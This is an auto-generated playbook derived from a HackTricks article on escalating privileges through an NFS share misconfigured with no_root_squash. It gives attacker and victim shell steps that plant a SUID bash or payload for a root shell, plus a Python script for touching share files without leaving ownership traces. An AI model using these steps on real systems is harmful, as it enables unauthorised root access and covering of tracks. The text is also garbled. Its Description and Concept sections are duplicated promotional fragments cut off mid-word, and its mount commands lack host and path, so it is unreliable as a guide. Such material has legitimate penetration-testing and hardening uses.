# Privilege Escalation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42D847F95D545BA4`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/nfs-no_root_squash-misconfiguration-pe.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/nfs-no_root_squash-misconfiguration-pe.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. Read the _ /etc/exports _ file, if you find some directory that is configured as no\_root\_squash, then you can access it from as a client and write inside that directory as if you were the local root of the machine. no\_root\_squash: This option basically gives authority to the root user on the client to access files on the NFS server as root. And this can lead to serious secur

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. Read the _ /etc/exports _ file, if you find some directory that is configured as no\_root\_squash, then you can access it from as a client and write inside that directory as if you were the local root of the machine. no\_root\_squash: This option basically gives authority to the root user on the client to access files on the NFS server as root. And this can lead to serious secur

## Objective

Reproduce the documented solution for Privilege Escalation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Remote Exploit
- Remote Exploit (command 2)
- Compiling the Library
- Bonus: NFShell for Stealthy File Access

## Tools

python, file

## Phases

### exploitation: Remote Exploit

If you have found this vulnerability, you can exploit it: Mounting that directory in a client machine, and as root copying inside the mounted folder the /bin/bash binary and giving it SUID rights, and executing from the victim machine that bash binary. Mounting that directory in a client machine, and as root copying inside the mounted folder our come compiled payload that will abuse the SUID permission, give to it SUID rights, and execute from the victim machine that binary (you can find here so

```bash
#Attacker, as root user
mkdir /tmp/pe
mount -t nfs : /tmp/pe
cd /tmp/pe
cp /bin/bash .
chmod +s bash

#Victim
cd 
./bash -p #ROOT shell
```

### exploitation: Remote Exploit (command 2)

If you have found this vulnerability, you can exploit it: Mounting that directory in a client machine, and as root copying inside the mounted folder the /bin/bash binary and giving it SUID rights, and executing from the victim machine that bash binary. Mounting that directory in a client machine, and as root copying inside the mounted folder our come compiled payload that will abuse the SUID permission, give to it SUID rights, and execute from the victim machine that binary (you can find here so

```bash
#Attacker, as root user
gcc payload.c -o payload
mkdir /tmp/pe
mount -t nfs : /tmp/pe
cd /tmp/pe
cp /tmp/payload .
chmod +s payload

#Victim
cd 
./payload #ROOT shell
```

### analysis: Compiling the Library

The library compilation steps might require adjustments based on the kernel version. In this specific case, the fallocate syscalls were commented out. The compilation process involves the following commands:

```bash
./bootstrap
./configure
make
gcc -fPIC -shared -o ld_nfs.so examples/ld_nfs.c -ldl -lnfs -I./include/ -L./lib/.libs/
```

### exploitation: Bonus: NFShell for Stealthy File Access

Once root access is obtained, to interact with the NFS share without changing ownership (to avoid leaving traces), a Python script (nfsh.py) is used. This script adjusts the uid to match that of the file being accessed, allowing for interaction with files on the share without permission issues: Run like:

```python
#!/usr/bin/env python
# script from https://www.errno.fr/nfs_privesc.html
import sys
import os

def get_file_uid(filepath):
    try:
        uid = os.stat(filepath).st_uid
    except OSError as e:
        return get_file_uid(os.path.dirname(filepath))
    return uid

filepath = sys.argv[-1]
uid = get_file_uid(filepath)
os.setreuid(uid, uid)
os.system(' '.join(sys.argv[1:]))
```

**Expected:** # ll ./mount/
drwxr-x---  6 1008 1009 1024 Apr  5  2017 9.3_old

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/nfs-no_root_squash-misconfiguration-pe.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/nfs-no_root_squash-misconfiguration-pe.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
